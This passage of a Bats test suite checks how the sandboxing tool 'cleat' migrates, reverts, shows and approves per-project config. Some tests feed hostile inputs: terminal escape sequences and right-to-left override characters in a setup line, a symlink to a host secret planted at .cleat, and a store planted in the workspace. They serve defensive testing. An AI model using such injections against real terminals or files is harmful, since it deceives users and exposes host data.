  run test -f "$CLEAT_TRUST_FILE"
  assert_success
  run bash -c 'ls -A "$1" | grep -vc "^\."' _ "$CLEAT_CONFIG_DIR/approved"
  assert_output "1"
  _cfg_migrate
  run bash -c 'ls -A "$1" | grep -vc "^\."' _ "$CLEAT_CONFIG_DIR/approved"
  assert_output "3"
  run _copy_of "$a"
  assert_output "$(printf '[caps]\ngit')"
  run _copy_of "$b"
  assert_output "$(printf '[caps]\nssh')"
  run _copy_of "$c"
  assert_output "$(printf '[caps]\nenv')"
  run test -e "$CLEAT_TRUST_FILE"
  assert_failure
}

# Y8 of the lead's rulings: an upgrade of more than a few projects says one
# dim line before it starts, on stderr, never into a stdout a script reads.
@test "upgrade: more than a few projects say one dim line on stderr first, fewer say nothing" {
  _up_setup
  local a="$TEST_TEMP/up8a" b="$TEST_TEMP/up8b" c="$TEST_TEMP/up8c"
  mkdir -p "$a" "$b" "$c"
  printf '[caps]\ngit\n' > "$a/.cleat"
  printf '[caps]\nssh\n' > "$b/.cleat"
  printf '[caps]\nenv\n' > "$c/.cleat"
  _v160 trust "$a"
  _v160 trust "$b"
  _v160 trust "$c"
  cp "$CLEAT_TRUST_FILE" "$TEST_TEMP/trust.keep"
  _CFG_MIGRATE_SAY_OVER=2
  _cfg_migrate > "$TEST_TEMP/m.out" 2> "$TEST_TEMP/m.err"
  run cat "$TEST_TEMP/m.out"
  assert_output ""
  run sed $'s/\033\\[[0-9;]*m//g' "$TEST_TEMP/m.err"
  assert_output "  ▸ Moving the approvals of 3 projects to the new store, once."
  # Three projects under a bound of three: nothing is said.
  rm -rf "$CLEAT_CONFIG_DIR/approved"
  cp "$TEST_TEMP/trust.keep" "$CLEAT_TRUST_FILE"
  _CFG_MIGRATE_SAY_OVER=3
  run _cfg_migrate
  assert_output ""
  run _copy_of "$c"
  assert_output "$(printf '[caps]\nenv')"
}

# Y8: a cleat whose wait for the lock of a running upgrade ends while the old
# rows are not all moved asks nothing and writes no approval: a no or an
# untrust of a project not moved yet would be lost or undone when the
# upgrade reaches it.
@test "upgrade: a cleat whose wait for a running upgrade ends asks nothing and writes no approval" {
  _up_setup
  local p="$TEST_TEMP/up8w"
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  _v160 trust "$p"
  printf '[caps]\ngit\ndocker\n' > "$p/.cleat"
  eval "_y8_real_take() $(declare -f _open_lock_take | sed 1d)"
  _open_lock_take() { case "$1" in */.migrate.lock) return 1 ;; esac; _y8_real_take "$@"; }
  _person
  run resolve_caps "$p" <<< "y"
  assert_output --partial "Another cleat is moving approvals to the new store"
  refute_output --partial "Apply it"
  run cmd_untrust "$p"
  assert_failure
  assert_output --partial "Try again in a moment"
  run cmd_trust --yes "$p"
  assert_failure
  assert_output --partial "Try again in a moment"
  run test -e "$CLEAT_CONFIG_DIR/approved/$(printf '%s' "$p" | _md5 | awk '{print $1}')"
  assert_failure
  run test -f "$CLEAT_TRUST_FILE"
  assert_success
}

# Y9 of the lead's rulings: cleat untrust drops the project's rows from the
# trust file the upgrade kept too. The rows of another project stay.
@test "upgrade: cleat untrust drops the project's rows from the kept old trust file" {
  _up_setup
  local a="$TEST_TEMP/up9a" b="$TEST_TEMP/up9b"
  mkdir -p "$a" "$b"
  printf '[caps]\ngit\n' > "$a/.cleat"
  printf '[caps]\nssh\n' > "$b/.cleat"
  _v160 trust "$a"
  _v160 trust "$b"
  _cfg_migrate
  run grep -c "^$a	" "$CLEAT_TRUST_FILE.migrated"
  assert_output "1"
  run cmd_untrust "$a"
  assert_success
  run grep -c "^$a	" "$CLEAT_TRUST_FILE.migrated"
  assert_output "0"
  run grep -c "^$b	" "$CLEAT_TRUST_FILE.migrated"
  assert_output "1"
}

@test "upgrade: host variables v1.6.0 approved carry with their names" {
  _up_setup
  local p="$TEST_TEMP/up10"
  mkdir -p "$p"
  printf '[caps]\nenv\n' > "$CLEAT_GLOBAL_CONFIG"
  printf '[caps]\ngit\n' > "$p/.cleat"
  printf 'R154_UP\n' > "$p/.cleat.env"
  _v160 trust "$p"
  _cfg_migrate
  run _cfg_env_names "$p" .cleat.env
  assert_output "R154_UP"
}

# ── cleat trust --revert and --show ─────────────────────────────────────────

@test "revert: at a terminal it drains, asks default no and keeps the file on Enter" {
  local p="$TEST_TEMP/rv1"
  mkdir -p "$p"
  printf '# my comment\n[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  printf '[caps]\ndocker\n' > "$p/.cleat"
  _person
  _ui_drain() { echo DRAINED; }
  run cmd_trust --revert "$p" <<< ""
  assert_success
  assert_output --partial "DRAINED"
  assert_output --partial "Replace .cleat with the version you approved? Later edits are lost. [y/N]"
  assert_output --partial "Kept .cleat as it is."
  run cat "$p/.cleat"
  assert_output "$(printf '[caps]\ndocker')"
}

@test "revert: a yes writes back the bytes approved, comments and all" {
  local p="$TEST_TEMP/rv2"
  mkdir -p "$p"
  printf '# my comment\n[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  printf '[caps]\ndocker\n' > "$p/.cleat"
  _person
  run cmd_trust --revert "$p" <<< "y"
  assert_success
  assert_output --partial "Wrote the approved version back to .cleat"
  run cat "$p/.cleat"
  assert_output "$(printf '# my comment\n[caps]\ngit')"
}

@test "revert: off a terminal it needs --yes" {
  local p="$TEST_TEMP/rv3"
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  printf '[caps]\ndocker\n' > "$p/.cleat"
  _is_interactive() { return 1; }
  run cmd_trust --revert "$p"
  assert_failure
  assert_output --partial "Kept .cleat as it is. Run it again with"
  run cat "$p/.cleat"
  assert_output "$(printf '[caps]\ndocker')"
  run cmd_trust --revert --yes "$p"
  assert_success
  run cat "$p/.cleat"
  assert_output "$(printf '[caps]\ngit')"
}

@test "revert: after an edit through cleat config the copy itself is written back" {
  local p="$TEST_TEMP/rv4"
  mkdir -p "$p"
  printf '# old\n[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  cd "$p"
  cmd_config --project --enable ssh > /dev/null
  printf '[caps]\ndocker\n' > "$p/.cleat"
  run cmd_trust --revert --yes "$p"
  assert_success
  run cat "$p/.cleat"
  assert_output "$(printf '[caps]\ngit\nssh')"
}

@test "revert: no approval, nothing to write back" {
  local p="$TEST_TEMP/rv5"
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  run cmd_trust --revert --yes "$p"
  assert_failure
  assert_output --partial "No approved .cleat for this project"
}

@test "revert: never writes through a link the box planted at .cleat" {
  local p="$TEST_TEMP/rv6"
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  printf 'host secret\n' > "$TEST_TEMP/hostfile"
  rm -f "$p/.cleat"
  ln -s "$TEST_TEMP/hostfile" "$p/.cleat"
  run cmd_trust --revert --yes "$p"
  assert_success
  run cat "$TEST_TEMP/hostfile"
  assert_output "host secret"
  run test -L "$p/.cleat"
  assert_failure
  run cat "$p/.cleat"
  assert_output "$(printf '[caps]\ngit')"
}

@test "show: the copy, what waits and the approved setup, box text made safe on a terminal and through a pipe" {
  local p="$TEST_TEMP/sh1" esc rlo
  mkdir -p "$p"
  esc="$(printf '\033')"
  rlo="$(printf '\342\200\256')"
  printf '[caps]\ngit\n[setup]\necho ok%s]0;title\a %sevil\n' "$esc" "$rlo" > "$p/.cleat"
  approve_cleat "$p"
  printf '[caps]\ngit\ndocker\n[setup]\necho ok%s]0;title\a %sevil\n' "$esc" "$rlo" > "$p/.cleat"
  _is_tty() { return 0; }
  run cmd_trust --show "$p"
  assert_success
  assert_output --partial "The approved .cleat of"
  assert_output --partial "Waiting in .cleat, not applied"
  assert_output --partial "docker"
  assert_output --partial "Approved setup, as it runs"
  refute_output --partial "${esc}]0;"
  refute_output --partial "$rlo"
  # Off a terminal too (Y7 of the lead's rulings): a pipe into a pager or
  # into cat ends on a terminal.
  _is_tty() { return 1; }
  run cmd_trust --show "$p"
  assert_output --partial "Approved setup, as it runs"
  refute_output --partial "${esc}]0;"
  refute_output --partial "$rlo"
  # The binary itself, its stdout a pipe.
  run bash -c '"$1" trust --show "$2" | cat' x "$CLI" "$p"
  assert_output --partial "Waiting in .cleat, not applied"
  assert_output --partial "echo ok"
  refute_output --partial "${esc}]0;"
  refute_output --partial "$rlo"
}

@test "show: every payload line a launch does not show is in cleat trust --show" {
  local p="$TEST_TEMP/shlong" i f
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  for i in 01 02 03 04 05 06 07 08 09 10 11 12 13 14 15 16 17 18 19 20; do
    printf 'echo line%s\n' "$i" >> "$p/setup.sh"
  done
  printf '[caps]\ngit\ndocker\n[setup]\nscript ./setup.sh\n' > "$p/.cleat"
  # The launch shows fifteen and counts the rest.
  f="$TEST_TEMP/shlong.canon"
  _cfg_snapshot "$p"
  _cfg_canon "$_CFG_SNAP" "$_CFG_SNAP" > "$f"
  _cfg_payloads "$_CFG_SNAP" "$p"
  _cfg_snap_drop
  run _cfg_ask "$p" launch changed "$f" "$(_project_caps_file "$p")"
  assert_output --partial "more lines are not shown"
  refute_output --partial "echo line20"
  run cmd_trust --show "$p"
  assert_success
  assert_output --partial "docker (breaks isolation)"
  for i in 01 02 03 04 05 06 07 08 09 10 11 12 13 14 15 16 17 18 19 20; do
    assert_output --partial "echo line$i"
  done
  refute_output --partial "not shown"
  refute_output --partial "[y/N]"
}

@test "show: a tab of the file reaches no terminal" {
  local p="$TEST_TEMP/shtab"
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  printf '[caps]\ngit\n[fork]\nexclude = a\t\t\t\t\t\t\t\t\tY  x\n[setup]\necho a\t\t\tX\n' > "$p/.cleat"
  run cmd_trust --show "$p"
  assert_success
  assert_output --partial "Waiting in .cleat, not applied"
  refute_output --partial $'\t'
}

@test "upgrade: a project path with a backslash escape still matches its row" {
  _up_setup
  local p="$TEST_TEMP/we\\tird"
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  _v160 trust "$p"
  _cfg_migrate
  run _copy_of "$p"
  assert_output "$(printf '[caps]\ngit')"
}

@test "approved copy: box names and values hold under a natural-language locale" {
  local loc p="$TEST_TEMP/natloc"
  loc="$(ui_natural_locale)"
  [ -n "$loc" ] || skip "this host has no natural-language UTF-8 locale"
  # As the binary runs under it: the locale in LANG and every category but
  # the collation, which its first lines pin to C.
  unset LC_ALL
  LANG="$loc"; LC_CTYPE="$loc"; LC_MESSAGES="$loc"; LC_COLLATE=C
  export LANG LC_CTYPE LC_MESSAGES LC_COLLATE
  mkdir -p "$p"
  printf '[caps]\ngit\n[box.Dev.caps]\ndocker\n[box.dév.caps]\ndocker\n[box.ok.caps]\nssh\n[resources]\nmemory = ٤g\ncpus = ³\n' > "$p/.cleat"
  run _canon_of "$p"
  assert_success
  assert_output "$(printf '[caps]\ngit\n[box.ok.caps]\nssh')"
}

@test "approved copy: the store inside the workspace honours nothing and says why (W7)" {
  local ws="$TEST_TEMP/dots"
  mkdir -p "$ws/.config/cleat"
  CLEAT_CONFIG_DIR="$ws/.config/cleat"
  CLEAT_GLOBAL_CONFIG="$CLEAT_CONFIG_DIR/config"
  printf '[caps]\ndocker\n[resources]\nmemory = 8g\n' > "$ws/.cleat"
  _CFG_CONT_OF=""
  export CLEAT_TRUST_PROJECT=1
  run resolve_caps "$ws"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "Cleat's config folder is inside $ws, which this box can write."
  assert_output --partial "This project's .cleat is not read. Move XDG_CONFIG_HOME out of it."
  _CFG_DONE=""
  resolve_caps "$ws" > /dev/null 2>&1
  run cap_is_active docker
  assert_failure
  run test -e "$CLEAT_CONFIG_DIR/approved"
  assert_failure
}

@test "approved copy: where the store is contained the readers get a path that cannot exist" {
  local ws="$TEST_TEMP/dots2" id
  mkdir -p "$ws/.config/cleat"
  CLEAT_CONFIG_DIR="$ws/.config/cleat"
  # The box plants a whole store, the copy included, inside the workspace.
  id="$(printf '%s' "$ws" | _md5 | awk '{print $1}')"
  mkdir -p "$CLEAT_CONFIG_DIR/approved/$id"
  printf '%s\n' "$ws" > "$CLEAT_CONFIG_DIR/approved/$id/path"
  printf '%s\n' "$(_cfg_folder_id "$ws/.")" > "$CLEAT_CONFIG_DIR/approved/$id/ino"
  printf '[caps]\ndocker\n' > "$CLEAT_CONFIG_DIR/approved/$id/config"
  _CFG_CONT_OF=""
  run _project_caps_file "$ws"
  assert_output "/dev/null/cleat-no-approval"
}

@test "question: with setup, a key typed before it is drained first (J5)" {
  local f
  f="$(_prop_file '[setup]\necho hi\n')"
  _ui_drain() { echo DRAINED-BEFORE-SETUP; }
  run _ask "$f" first <<< "n"
  assert_output --partial "echo hi"
  assert_output --partial "DRAINED-BEFORE-SETUP"$'\n'"    Apply it?"
}

# B1-3: the store is mounted in no box. Every -v source of the recorded
# docker run, under each capability and in a fork box, resolved physically,
# is neither the store nor a folder above it.
_no_source_reaches_store() {
  local line src a found=0
  line="$(grep '^docker run ' "$DOCKER_CALLS" | tail -1)"
  [[ -n "$line" ]] || { echo "no docker run recorded"; return 1; }
  set -- $line
  while [[ $# -gt 0 ]]; do
    if [[ "$1" == -v ]]; then
      src="${2%%:*}"
      found=$((found + 1))
      a="$CLEAT_CONFIG_DIR/approved"
      while [[ -n "$a" ]]; do
        if [[ -e "$src" && -e "$a" && "$a" -ef "$src" ]]; then
          echo "the source $src is $a, the store or a folder above it"
          return 1
        fi
        a="${a%/*}"
      done
      shift
    fi
    shift
  done
  [[ $found -gt 3 ]] || { echo "only $found sources read"; return 1; }
}

@test "approved copy: no -v source of a box, under any capability or in a fork, reaches the store" {
  local p="$TEST_TEMP/vproj" cap
  mkdir -p "$p" "$HOME/.ssh" "$HOME/.config/gh"
  touch "$HOME/.gitconfig" "$HOME/.ssh/config"
  printf '[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  mock_docker_images "cleat"
  use_docker_stub
  for cap in "" git ssh env hooks gh docker; do
    : > "$DOCKER_CALLS"
    if [[ -n "$cap" ]]; then printf '[caps]\n%s\n' "$cap" > "$CLEAT_GLOBAL_CONFIG"; else rm -f "$CLEAT_GLOBAL_CONFIG"; fi
    _CFG_DONE=""
    run cmd_run "$p"
    run _no_source_reaches_store
    assert_success
  done
  : > "$DOCKER_CALLS"
  _FORK_REQUESTED=true
  _CFG_DONE=""
  run cmd_run "$p"
  run grep -c -- "-v $CLEAT_FORKS_DIR" "$DOCKER_CALLS"
  refute_output "0"
  run _no_source_reaches_store
  assert_success
}

# J5 of the lead's rulings, in a real terminal: a y and an Enter typed before
# the question is drawn are dropped, never taken for its answer.
@test "question: a y typed ahead in a real terminal is drained, not taken as the answer" {
  _pty_setup
  local id
  printf '[caps]\ndocker\n' > "$PROJECT/.cleat"
  # raw: is sent at once, before the program reads anything. A key: step
  # would wait for the question and so answer it.
  run pty_walk 24x80 trust -- "raw:y<ENTER>" "wait:Apply it?" asks "key:n<ENTER>" "wait:Nothing was approved." exit
  assert_success
  id="$(printf '%s' "$PROJECT" | _md5 | awk '{print $1}')"
  run test -e "$HOME/.config/cleat/approved/$id/config"
  assert_failure
  # The same walk with no key typed ahead and a yes approves: the test sees
  # an approval where there is one.
  run pty_walk 24x80 trust -- "wait:Apply it?" asks "key:y<ENTER>" "wait:Applied. Undo with" exit
  assert_success
  run test -e "$HOME/.config/cleat/approved/$id/config"
  assert_success
}

# J5 at a launch, in a real terminal: a y and an Enter typed before the
# question of class P (capabilities) are dropped, never taken as its yes.
# The release news is counted as seen and the update check is off, so the
# question is the first key read of the launch.
@test "question P: a y typed ahead of a launch in a real terminal is drained, not taken as the answer" {
  _pty_setup
  local id
  export CLEAT_NO_UPDATE_CHECK=1
  pty_news_seen
  printf '[caps]\ngit\n' > "$PROJECT/.cleat"
  id="$(printf '%s' "$PROJECT" | _md5 | awk '{print $1}')"
  run pty_walk 30x80 run -- "raw:y<ENTER>" "wait:Apply it?" asks "key:n<ENTER>" "wait:Container started" exit
  assert_success
  run test -e "$HOME/.config/cleat/approved/$id/config"
  assert_failure
  run test -e "$HOME/.config/cleat/approved/$id/declined"
  assert_success
}

# The same for the question of class S (the setup section).
@test "question S: a y typed ahead of a launch in a real terminal is drained, not taken as the answer" {
  _pty_setup
  local id
  export CLEAT_NO_UPDATE_CHECK=1
  pty_news_seen
  printf '[setup]\necho hello\n' > "$PROJECT/.cleat"
  id="$(printf '%s' "$PROJECT" | _md5 | awk '{print $1}')"
  run pty_walk 30x80 run -- "raw:y<ENTER>" "wait:Apply it?" asks "key:n<ENTER>" "wait:Container started" exit
  assert_success
  run test -s "$HOME/.config/cleat/approved/$id/setup"
  assert_failure
  run test -e "$HOME/.config/cleat/approved/$id/declined"
  assert_success
}

# ── Round H: the rm capability, ports and [browser] of a project ─────────────
# B-40 to B-46 of the design as the rulings change them (J4, section 2,
# QL-8 to QL-10, for [browser] R1 to R4 of round B of v1.7.1). Each kind
# is approved only by a person at a terminal on stdin and stdout: no
# environment switch, no flag and no pipe approves it.

# A yes of a person to everything the file of <project> holds.
_h_person_yes() {                        # <project>
  (
    _is_interactive() { return 0; }
    _cfg_snapshot "$1" || exit 1
    _cfg_payloads "$_CFG_SNAP" "$1"
    _cfg_approve "$1" PSH
    _ac_rc=$?
    _cfg_snap_drop
    exit "$_ac_rc"
  )
}

_H_FILE='[caps]\ngit\nunsafe-rm\n[ports]\n3000\n5173\n[browser]\norigin = docs.example.com\n'

@test "round H: a person's yes at a terminal approves the rm capability, ports and [browser] and the store records it" {
  local p="$TEST_TEMP/h1"
  mkdir -p "$p"
  printf "$_H_FILE" > "$p/.cleat"
  _person
  _term_size() { printf '30 80'; }
  run resolve_caps "$p" <<< "y"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "    Host access     git"
  assert_line "    Ports           3000, 5173, on localhost while a session runs"
  assert_line "    Browser         the box may open only docs.example.com in your browser"
  assert_line "    Deletes         $(_cap_description even-more-dangerous)"
  _CFG_DONE=""
  resolve_caps "$p" < /dev/null > /dev/null 2>&1
  run cap_is_active even-more-dangerous
  assert_success
  run printf '%s' "$_CFG_PORTS"
  assert_output "$(printf '3000\n5173')"
  run printf '%s|%s' "$_CFG_BROWSER_STATE" "$_CFG_BROWSER_HOSTS"
  assert_output "list|docs.example.com"
  _cfg_dir "$p"
  run cat "$_CFG_D/person"
  assert_output "$(printf '[caps]\teven-more-dangerous\n[ports]\t3000\n[ports]\t5173\n[browser]\tallow = only\n[browser]\torigin = docs.example.com')"
  # A copy that holds them with no record of a person's yes is not honoured
  # (J4): what an earlier build or a hand edit made.
  rm -f "$_CFG_D/person"
  _CFG_DONE=""
  _CFG_COPY_SEEN=""
  _is_interactive() { return 1; }
  _is_tty() { return 1; }
  resolve_caps "$p" < /dev/null > "$TEST_TEMP/h1.out" 2>&1
  run cap_is_active even-more-dangerous
  assert_failure
  run printf '%s|%s|%s' "$_CFG_PORTS" "$_CFG_BROWSER_STATE" "$_CFG_BROWSER_HOSTS"
  assert_output "|safe|"
  run sed $'s/\033\\[[0-9;]*m//g' "$TEST_TEMP/h1.out"
  assert_output --partial "! Not applied from .cleat, no terminal to ask: even-more-dangerous, ports, browser"
}

@test "round H: a project first seen applies none of the three kinds on Enter" {
  local p="$TEST_TEMP/h2"
  mkdir -p "$p"
  printf "$_H_FILE" > "$p/.cleat"
  _person
  _term_size() { printf '30 80'; }
  run resolve_caps "$p" <<< ""
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "    Apply it? [y/N]"
  assert_output --partial "  ▸ Not applied. The box starts without it."
  _CFG_DONE=""
  _is_interactive() { return 1; }
  resolve_caps "$p" < /dev/null > /dev/null 2>&1
  run cap_is_active even-more-dangerous
  assert_failure
  run printf '%s|%s|%s' "$_CFG_PORTS" "$_CFG_BROWSER_STATE" "$_CFG_BROWSER_HOSTS"
  assert_output "|safe|"
}

@test "round H: stdin from a pipe approves none of the three kinds, cleat trust --yes neither" {
  local p="$TEST_TEMP/h3"
  mkdir -p "$p"
  printf "$_H_FILE" > "$p/.cleat"
  # The approval itself takes class H only from a person.
  _cfg_snapshot "$p"
  _cfg_payloads "$_CFG_SNAP" "$p"
  _cfg_approve "$p" PSH < /dev/null
  _cfg_snap_drop
  run _copy_of "$p"
  assert_output "$(printf '[caps]\ngit')"
  # A pipe of yes into cleat trust: stdin is no terminal.
  run cmd_trust --yes "$p" <<< "y"
  assert_failure
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "! Not approved without a person at a terminal: even-more-dangerous, ports, browser"
  _cfg_dir "$p"
  run test -e "$_CFG_D/person"
  assert_failure
}

@test "round H: neither environment switch nor the flag approves the three kinds, a person is still asked" {
  local p="$TEST_TEMP/h4"
  mkdir -p "$p"
  printf "$_H_FILE"'[setup]\necho hi\n' > "$p/.cleat"
  export CLEAT_TRUST_PROJECT=1 CLEAT_TRUST_SETUP=1
  _CLI_TRUST_PROJECT=1
  _CLI_TRUST_SETUP=1
  run resolve_caps "$p" < /dev/null
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "! Not applied from .cleat, no terminal to ask: even-more-dangerous, ports, browser"
  run _copy_of "$p"
  assert_output "$(printf '[caps]\ngit\n[setup]\necho hi')"
  # At a terminal the switches approve their classes and the three kinds
  # are asked about: a no leaves them out.
  _person
  _term_size() { printf '30 80'; }
  _CFG_DONE=""
  run resolve_caps "$p" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "    Deletes         $(_cap_description even-more-dangerous)"
  refute_output --partial "Host access"
  _CFG_DONE=""
  _is_interactive() { return 1; }
  resolve_caps "$p" < /dev/null > /dev/null 2>&1
  run cap_is_active even-more-dangerous
  assert_failure
  run printf '%s|%s|%s' "$_CFG_PORTS" "$_CFG_BROWSER_STATE" "$_CFG_BROWSER_HOSTS"
  assert_output "|safe|"
  unset CLEAT_TRUST_PROJECT CLEAT_TRUST_SETUP
  _CLI_TRUST_PROJECT=0
  _CLI_TRUST_SETUP=0
}

@test "round H: the state of [browser] stays in this process, the global config untouched and the fingerprint the same" {
  local p="$TEST_TEMP/h5" fp0 fp1
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  printf '[caps]\nssh\n[browser]\norigin = global.example.com\n' > "$CLEAT_GLOBAL_CONFIG"
  cp "$CLEAT_GLOBAL_CONFIG" "$TEST_TEMP/global.before"
  _h_person_yes "$p"
  _CFG_DONE=""
  resolve_caps "$p" < /dev/null > /dev/null 2>&1
  fp0="$(compute_config_fingerprint "$p")"
  printf "$_H_FILE" > "$p/.cleat"
  _h_person_yes "$p"
  _CFG_DONE=""
  resolve_caps "$p" < /dev/null > /dev/null 2>&1
  run cap_is_active even-more-dangerous
  assert_success
  fp1="$(compute_config_fingerprint "$p")"
  run test "$fp0" = "$fp1"
  assert_success
  run cmp "$CLEAT_GLOBAL_CONFIG" "$TEST_TEMP/global.before"
  assert_success
  # A plain variable of this process: no child and no other cleat sees it.
  run printf '%s|%s' "$_CFG_BROWSER_STATE" "$_CFG_BROWSER_HOSTS"
  assert_output "list|docs.example.com"
  run bash -c 'printf "%s|%s" "${_CFG_BROWSER_STATE-unset}" "${_CFG_BROWSER_HOSTS-unset}"'
  assert_output "unset|unset"
  run _bridge_origin_persisted docs.example.com
  assert_failure
}

@test "round H: browser entries refuse local hosts, keep at most 32 and have no box form" {
  local p="$TEST_TEMP/h6" i
  mkdir -p "$p"
  {
    printf '[caps]\ngit\n[browser]\norigin = localhost\norigin = 127.0.0.1\norigin = 192.168.1.4\norigin = intranet.local\norigin = not a host\n'
    for i in $(seq 1 40); do printf 'origin = h%02d.example.com\n' "$i"; done
    printf '[box.dev.browser]\norigin = dev.example.com\n'
  } > "$p/.cleat"
  run _canon_of "$p"
  refute_output --partial "localhost"
  refute_output --partial "127.0.0.1"
  refute_output --partial "192.168"
  refute_output --partial "intranet"
  refute_output --partial "dev.example.com"
  run grep -c '^origin = ' <<< "$output"
  assert_output "32"
  run grep -c '^origin = h33.example.com$' <<< "$(_canon_of "$p")"
  assert_output "0"
  _is_interactive() { return 1; }
  run resolve_caps "$p" < /dev/null
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "Ignoring an origin of [browser] in the project .cleat: localhost, 127.0.0.1, 192.168.1.4 (+2 more)"
  assert_output --partial "[browser] in .cleat names 45 origins. At most 32 are kept."
  assert_output --partial "Unknown section [box.dev.browser]"
}

# Each origin value costs a process of the parser: at most 64 are parsed,
# the first of the file, so a file of 1000 origin lines costs 64 parses.
@test "round H: at most 64 origin values are parsed" {
  local i vals=""
  for i in $(seq 1 1000); do vals+="h$i.example.com"$'\n'; done
  eval "_hc_real() $(declare -f _bridge_entry_host | tail -n +2)"
  _bridge_entry_host() { printf 'x\n' >> "$TEST_TEMP/parsed"; _hc_real "$@"; }
  : > "$TEST_TEMP/parsed"
  _cfg_hosts_of "$vals"
  run awk 'END { print NR }' "$TEST_TEMP/parsed"
  assert_output "64"
  run printf '%s %s' "$_CFG_HOSTS_T" "$_CFG_HOSTS_N"
  assert_output "1000 64"
}

# B-40 and QL-9: one canonical decimal box port a line, 1 to 65535, at most 8
# a box (the lowest kept), never a host port. [ports] is the default box's
# alone and never inherited.
@test "round H: a port line is one box port, the hostile ones dropped and named, at most 8 the lowest" {
  local p="$TEST_TEMP/h7" i
  mkdir -p "$p"
  {
    printf '[caps]\ngit\n[ports]\n'
    printf '08\n+80\n-1\n0\n65536\n123456\n3000:80\n3000-3005\n3000/tcp\nhttp\n\331\243\331\240\331\240\331\240\n\357\274\223\n1e3\n'
    for i in 9000 8000 7000 6000 5000 4000 3000 2000 1000 65535; do printf '%s\n' "$i"; done
  } > "$p/.cleat"
  run _canon_of "$p"
  assert_output "$(printf '[caps]\ngit\n[ports]\n1000\n2000\n3000\n4000\n5000\n6000\n7000\n8000')"
  _is_interactive() { return 1; }
  run resolve_caps "$p" < /dev/null
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "Ignoring a line of [ports] in the project .cleat that is no box port: 08, +80, -1 (+10 more)"
  assert_output --partial "[ports] in .cleat names 10 ports. The 8 lowest are kept."
  # Under a natural locale the ranges of a pattern take other digits: every
  # digit is spelled out.
  local loc
  loc="$(ui_natural_locale)"
  [ -n "$loc" ] || skip "this host has no natural-language UTF-8 locale"
  LC_ALL="$loc"
  export LC_ALL
  run _canon_of "$p"
  assert_output "$(printf '[caps]\ngit\n[ports]\n1000\n2000\n3000\n4000\n5000\n6000\n7000\n8000')"
}

@test "round H: [ports] is the default box's alone, a box's own section replaces it" {
  local p="$TEST_TEMP/h8"
  mkdir -p "$p"
  printf '[caps]\ngit\n[ports]\n3000\n[box.api.ports]\n8080\n' > "$p/.cleat"
  _h_person_yes "$p"
  _is_interactive() { return 1; }
  _BOX=main
  resolve_caps "$p" < /dev/null > /dev/null 2>&1
  run printf '%s' "$_CFG_PORTS"
  assert_output "3000"
  _BOX=dev
  _CFG_DONE=""
  resolve_caps "$p" < /dev/null > /dev/null 2>&1
  run printf '%s' "$_CFG_PORTS"
  assert_output ""
  _BOX=api
  _CFG_DONE=""
  resolve_caps "$p" < /dev/null > /dev/null 2>&1
  run printf '%s' "$_CFG_PORTS"
  assert_output "8080"
  printf '[caps]\ngit\n[ports]\n3000\n[box.main.ports]\n4000\n' > "$p/.cleat"
  _h_person_yes "$p"
  _BOX=main
  _CFG_DONE=""
  resolve_caps "$p" < /dev/null > /dev/null 2>&1
  run printf '%s' "$_CFG_PORTS"
  assert_output "4000"
  unset _BOX
}

# Round Q's rule for the three kinds: a start speaks only of what changes for
# its own box. A changed file shows ports under Added and gone, [browser]
# in one row of its new state (R4 of round B of v1.7.1).
@test "round H: a change of the three kinds shows its rows, a start only what changes for its box" {
  local p="$TEST_TEMP/h9"
  mkdir -p "$p"
  printf "$_H_FILE" > "$p/.cleat"
  _h_person_yes "$p"
  printf '[caps]\ngit\n[ports]\n3000\n8080\n[browser]\norigin = docs.example.com\norigin = api.example.com\n[box.web.ports]\n4000\n' > "$p/.cleat"
  _person
  _term_size() { printf '30 80'; }
  run resolve_caps "$p" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "  ▸ This project's .cleat changed since you approved it"
  assert_line "    Ports added     8080, on localhost while a session runs"
  assert_line "    Ports gone      5173"
  assert_line "    Browser         the box may open only api.example.com, docs.example.com in"
  assert_line "                                          your browser"
  assert_line "    Deletes gone    $(_cap_description even-more-dangerous)"
  assert_line "    Box web"
  assert_line "    Ports           4000, on localhost while a session runs"
  # Only box web's own section changed: a start of box dev asks about the
  # browser host and the rm switch (every box), never about the ports.
  printf "$_H_FILE"'[box.web.ports]\n4000\n' > "$p/.cleat"
  _BOX=dev
  _CFG_DONE=""
  run resolve_caps "$p" <<< "n"
  assert_output ""
  _BOX=web
  _CFG_DONE=""
  run resolve_caps "$p" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "    Ports           4000, on localhost while a session runs"
  unset _BOX
}

# Fix 1 of round H: a box with no caps section in the file nor in the copy
# reads the bare [caps] on both sides. When that holds the rm switch on both
# sides, no Deletes gone stands under the box's name.
@test "round H: a box that reads the bare rm switch on both sides has no Deletes gone row" {
  local p="$TEST_TEMP/h9b"
  mkdir -p "$p"
  printf '[caps]\ngit\neven-more-dangerous\n[box.dev.resources]\nmemory = 4g\n' > "$p/.cleat"
  _h_person_yes "$p"
